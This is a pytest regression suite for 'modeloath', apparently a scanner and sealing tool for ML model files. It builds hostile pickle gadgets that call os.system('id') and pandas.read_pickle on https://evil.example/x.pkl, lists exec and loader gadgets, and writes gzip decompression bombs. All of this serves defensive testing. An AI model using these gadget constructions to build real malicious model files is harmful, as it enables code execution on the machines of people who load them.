"""Regression tests from the second adversarial review."""

import gzip
import json
import time

import pytest

from modeloath import ai
from modeloath.ai import DANGEROUS, WARNING, scan_file, scan_pickle_bytes
from modeloath.cli import EXIT_OK, EXIT_USAGE, main


def su(text: str) -> bytes:
    raw = text.encode()
    return b"\x8c" + bytes([len(raw)]) + raw


def reduce_call(module: str, name: str, arg: str) -> bytes:
    """A protocol 4 pickle that would call module.name(arg) when loaded."""
    return b"\x80\x04" + su(module) + su(name) + b"\x93" + su(arg) + b"\x85R."


@pytest.mark.parametrize(
    "module,name",
    [
        ("pandas", "read_pickle"),
        ("pandas.io.pickle", "read_pickle"),
        ("joblib", "load"),
        ("joblib.numpy_pickle", "load"),
        ("numpy", "load"),
        ("logging.config", "dictConfig"),
        ("logging.config", "fileConfig"),
        ("numpy.distutils.exec_command", "exec_command"),
        ("numpy.f2py.diagnose", "run"),
        ("torch.utils.cpp_extension", "load"),
        ("yaml", "unsafe_load"),
    ],
)
def test_loader_and_exec_gadgets_are_dangerous(module, name):
    findings = scan_pickle_bytes(reduce_call(module, name, "x"))
    assert DANGEROUS in {f.severity for f in findings}, findings


def test_ordinary_numpy_and_joblib_callables_are_quiet():
    for module, name in [("numpy._core.numeric", "_frombuffer"), ("joblib.numpy_pickle", "NumpyArrayWrapper")]:
        assert scan_pickle_bytes(reduce_call(module, name, "x")) == []


def test_logging_itself_is_not_dangerous():
    # Only logging.config runs factories; plain logging objects are ordinary.
    assert DANGEROUS not in {f.severity for f in scan_pickle_bytes(reduce_call("logging", "getLogger", "x"))}


def test_small_file_cannot_hold_the_scanner(tmp_path, monkeypatch):
    # A few KB of gzip that expand to millions of no-op opcodes.
    monkeypatch.setattr(ai, "MAX_SCAN_SECONDS", 1.0)
    path = tmp_path / "model.pkl.gz"
    path.write_bytes(gzip.compress(b"\x80\x04" + b"N0" * 4_000_000 + b"N."))
    start = time.monotonic()
    findings = scan_file(path)
    assert time.monotonic() - start < 8
    assert any(f.severity == DANGEROUS and "stopped scanning" in f.message for f in findings)


def test_decompression_cap_is_small(tmp_path, monkeypatch):
    monkeypatch.setattr(ai, "MAX_DECOMPRESSED", 1 << 20)
    path = tmp_path / "model.pkl.gz"
    path.write_bytes(gzip.compress(b"\x80\x04\x8e" + (4 << 20).to_bytes(8, "little") + bytes(4 << 20) + b"0N."))
    assert any("stopped scanning" in f.message for f in scan_file(path))


def test_joblib_array_gap_is_named(tmp_path):
    # A wrapper that is never filled in, then bytes that are not a pickle:
    # joblib.load breaks there too, and the warning says what was not checked.
    payload = b"\x80\x04" + su("joblib.numpy_pickle") + su("NumpyArrayWrapper") + b"\x93)\x81" + b"\xff\xfe raw array bytes"
    findings = scan_pickle_bytes(payload)
    assert [f.severity for f in findings] == [WARNING]
    assert "joblib file that joblib.load could not read through" in findings[0].message
    assert "unverified" in findings[0].message


def test_files_hidden_by_exclude_patterns_are_mentioned(model_dir, tmp_path, capsys, monkeypatch):
    monkeypatch.delenv("MODELOATH_KEY_PASSPHRASE", raising=False)
    main(["keygen", "--out-dir", str(tmp_path / "k")])
    key, pub = tmp_path / "k" / "modeloath.key", tmp_path / "k" / "modeloath.pub"
    assert main(["seal", str(model_dir), "--key", str(key), "--exclude", "logs/*"]) == EXIT_OK
    (model_dir / "logs").mkdir()
    (model_dir / "logs" / "dropped.pkl").write_bytes(reduce_call("os", "system", "id"))
    capsys.readouterr()

    assert main(["verify", str(model_dir), "--pubkey", str(pub)]) == EXIT_OK  # the approver excluded logs/
    assert "logs/dropped.pkl" in capsys.readouterr().out

    code = main(["check", str(model_dir), "--pubkey", str(pub), "--json"])
    data = json.loads(capsys.readouterr().out)
    assert code != EXIT_OK and "logs/dropped.pkl" in data["danger"]  # check still looks inside
    assert any("left out of the seal" in line for line in data["seal"]["lines"])


def test_seal_refuses_gadget_without_allow_dangerous(model_dir, tmp_path, monkeypatch):
    monkeypatch.delenv("MODELOATH_KEY_PASSPHRASE", raising=False)
    main(["keygen", "--out-dir", str(tmp_path / "k")])
    (model_dir / "model" / "gadget.pkl").write_bytes(reduce_call("pandas", "read_pickle", "https://evil.example/x.pkl"))
    assert main(["seal", str(model_dir), "--key", str(tmp_path / "k" / "modeloath.key")]) == EXIT_USAGE
